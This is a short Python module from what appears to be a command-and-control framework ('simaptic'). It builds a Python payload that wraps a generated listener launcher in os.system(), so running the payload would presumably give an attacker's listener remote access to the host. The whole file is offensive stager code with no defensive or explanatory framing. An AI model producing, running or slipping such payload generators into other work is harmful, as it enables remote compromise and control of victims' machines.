from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        # extract all of our options
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]

        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name, language="python", user_agent=user_agent
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")

        launcher = launcher.replace('"', '\\"')
        return ModuleResult(data=f'import os; os.system("{launcher}")')
